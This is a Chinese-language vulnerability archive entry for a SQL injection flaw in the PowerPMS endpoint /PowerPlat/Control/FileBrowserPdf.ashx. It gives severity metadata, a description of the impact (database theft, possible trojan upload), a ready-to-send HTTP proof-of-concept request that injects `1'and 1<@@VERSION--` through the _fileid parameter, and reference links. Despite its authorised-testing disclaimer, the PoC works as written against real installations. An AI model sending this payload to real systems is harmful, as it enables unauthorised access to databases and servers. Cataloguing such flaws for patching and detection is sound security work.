---
title: 普华Powerpms FileBrowserPdf.ashx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: PowerPMS
published: '2025-07-23'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9720.html
biupoc_url: https://poc.biu.life/ti/kMAC-qeuNqU33_T_7GQ8Ytk5sgC9jfgOC2vgEbn4WS7Hbfjscg7ONx8iX8DdtKA6aqZD_1RgH2zYBsPYIwtxXr9_EXKUWYtuZfSj
references:
- https://mrxn.net/jswz/powerpms-Control-FileBrowserPdf-sqli-2.html
- https://ddpoc.com/DVB-2025-9720.html
- https://nosec.org/m/share/5904.html
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://github.com/leyiang12138/-POC-
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
---

# 普华Powerpms FileBrowserPdf.ashx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kMAC-qeuNqU33_T_7GQ8Ytk5sgC9jfgOC2vgEbn4WS7Hbfjscg7ONx8iX8DdtKA6aqZD_1RgH2zYBsPYIwtxXr9_EXKUWYtuZfSj) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：PowerPMS
- **收录日期**：2025-07-23
- **PoC 状态**：Public

## 描述

普华Powerpms FileBrowserPdf.ashx SQL注入漏洞，攻击者除了可以利用 SQL注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。

## PoC

```http
POST /PowerPlat/Control/FileBrowserPdf.ashx HTTP/1.1
Host: 

_fileid=1'and 1<@@VERSION--
```

独立文件：[`pocs/2025/2025_普华powerpms-filebrowserpdf-ashx-sql注入漏洞.http`](../../pocs/2025/2025_普华powerpms-filebrowserpdf-ashx-sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-9720.html
- https://mrxn.net/jswz/powerpms-Control-FileBrowserPdf-sqli-2.html
- https://ddpoc.com/DVB-2025-9720.html
- https://nosec.org/m/share/5904.html
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://github.com/leyiang12138/-POC-
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
